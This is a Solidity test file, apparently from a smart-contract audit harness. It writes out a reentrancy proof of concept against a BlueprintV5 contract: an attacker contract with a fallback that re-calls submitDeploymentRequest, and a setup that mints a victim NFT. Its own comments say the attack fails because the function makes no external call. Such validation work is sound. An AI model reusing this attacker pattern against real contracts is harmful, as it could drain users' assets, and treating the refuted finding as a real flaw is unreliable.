// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract ReentrantWorker_9001_L02_r1 {
    BlueprintV5 public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;
    bool public reenterSuccess;

    constructor(BlueprintV5 _bp) {
        blueprint = _bp;
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    fallback() external {
        reentered = true;
        try blueprint.submitDeploymentRequest(projectId, requestID) {
            reenterSuccess = true;
        } catch {}
    }
}

contract Exploit_9001_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        address victim = address(0xBEEF);
        nft.mint(victim, 1);

        blueprint.setNFTContractAddress(address(nft));

        vm.prank(victim);
        blueprint.createAgentWithNFT(projectId, "base64Proposal", address(0), "https://server", 1);

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);

        ReentrantWorker_9001_L02_r1 worker = new ReentrantWorker_9001_L02_r1(blueprint);
        _attacker(address(worker));
        _victim(victim);

        worker.attack(projectId, requestID);

        // Claimed reentrancy: fallback should have been invoked during submitDeploymentRequest.
        // submitDeploymentRequest makes no external call, so this assertion fails.
        assertTrue(worker.reentered(), "reentrancy did not occur: no external call in submitDeploymentRequest");
    }
}
